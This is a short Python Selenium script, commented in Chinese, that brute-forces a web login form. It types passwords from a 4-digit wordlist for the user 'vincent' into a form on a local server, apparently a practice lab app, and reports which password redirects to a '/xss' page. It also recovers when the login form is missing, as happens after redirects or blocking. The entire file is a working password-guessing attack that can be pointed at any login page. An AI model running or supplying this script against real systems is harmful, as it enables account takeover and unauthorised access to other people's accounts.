from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
import time

# ====== 設定 ======
URL = "http://127.0.0.1:5000/login"
USERNAME = "vincent"
DICT_FILE = "4位數密碼.txt"

# ====== 開啟瀏覽器 ======
driver = webdriver.Chrome()
driver.get(URL)
time.sleep(1)

# 讀取字典
with open(DICT_FILE, "r", encoding="utf-8") as f:
    passwords = [line.strip() for line in f]

index = 0  # 記錄跑到哪個密碼

try:
    while True:
        # ⭐ 成功判斷（看網址是否跳轉）
        if "/xss" in driver.current_url:
            print("🎉 成功！密碼是：", passwords[index-1])
            break

        try:
            # 找登入框
            user_input = driver.find_element(By.NAME, "username")
            pass_input = driver.find_element(By.NAME, "password")

            # 還有密碼沒試
            if index < len(passwords):
                pwd = passwords[index]
                print(f"嘗試密碼：{pwd}")

                user_input.clear()
                pass_input.clear()

                user_input.send_keys(USERNAME)
                pass_input.send_keys(pwd)
                pass_input.send_keys(Keys.RETURN)

                index += 1
                time.sleep(0.6)

            else:
                print("❌ 字典跑完，沒有成功")
                break

        except NoSuchElementException:
            # 被跳頁或封鎖時回到登入頁
            print("⚠ 偵測不到登入框，返回 login 頁面...")
            driver.get(URL)
            time.sleep(1)

        except Exception as e:
            print("發生錯誤：", e)
            time.sleep(1)

except KeyboardInterrupt:
    print("⛔ 手動停止程式")

finally:
    input("按 Enter 才會關閉瀏覽器...")
    driver.quit()